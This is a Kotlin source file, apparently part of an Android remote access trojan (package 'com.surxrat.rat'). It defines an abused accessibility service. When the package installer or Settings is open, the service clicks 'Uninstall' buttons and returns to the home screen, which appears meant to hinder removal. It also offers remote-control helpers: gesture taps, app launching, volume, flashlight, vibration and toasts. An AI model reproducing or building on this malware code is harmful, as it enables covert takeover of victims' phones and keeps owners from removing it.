package com.surxrat.rat

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.content.Context
import android.graphics.Path
import android.hardware.camera2.CameraManager
import android.media.AudioManager
import android.os.Build
import android.os.VibrationEffect
import android.os.Vibrator
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.widget.Toast

class AccessibilityService : AccessibilityService() {
    companion object { var instance: AccessibilityService? = null }

    override fun onServiceConnected() { instance = this }

    override fun onAccessibilityEvent(e: AccessibilityEvent?) {
        val ev = e ?: return
        val pkg = ev.packageName?.toString() ?: return
        if (pkg.contains("packageinstaller") || pkg == "com.android.settings") {
            rootInActiveWindow?.findAccessibilityNodeInfosByText("Uninstall")?.forEach {
                it.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                performGlobalAction(GLOBAL_ACTION_HOME)
            }
        }
    }

    override fun onInterrupt() {}

    fun tap(x: Float, y: Float) {
        val p = Path().apply { moveTo(x, y) }
        dispatchGesture(GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(p, 0, 100)).build(), null, null)
    }

    fun toast(t: String) = Toast.makeText(this, t, Toast.LENGTH_LONG).show()

    fun vibrate(ms: Long) {
        val v = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
        if (Build.VERSION.SDK_INT >= 26)
            v.vibrate(VibrationEffect.createOneShot(ms, VibrationEffect.DEFAULT_AMPLITUDE))
        else v.vibrate(ms)
    }

    fun flashlight(on: Boolean) {
        try {
            val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val id = cm.cameraIdList.firstOrNull {
                cm.getCameraCharacteristics(it)
                    .get(android.hardware.camera2.CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
            }
            id?.let { cm.setTorchMode(it, on) }
        } catch (_: Exception) {}
    }

    fun setVolume(stream: Int, level: Int) {
        val am = getSystemService(Context.AUDIO_SERVICE) as AudioManager
        am.setStreamVolume(stream, level, 0)
    }

    fun openApp(pkg: String) {
        val i = packageManager.getLaunchIntentForPackage(pkg) ?: return
        i.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
        startActivity(i)
    }
}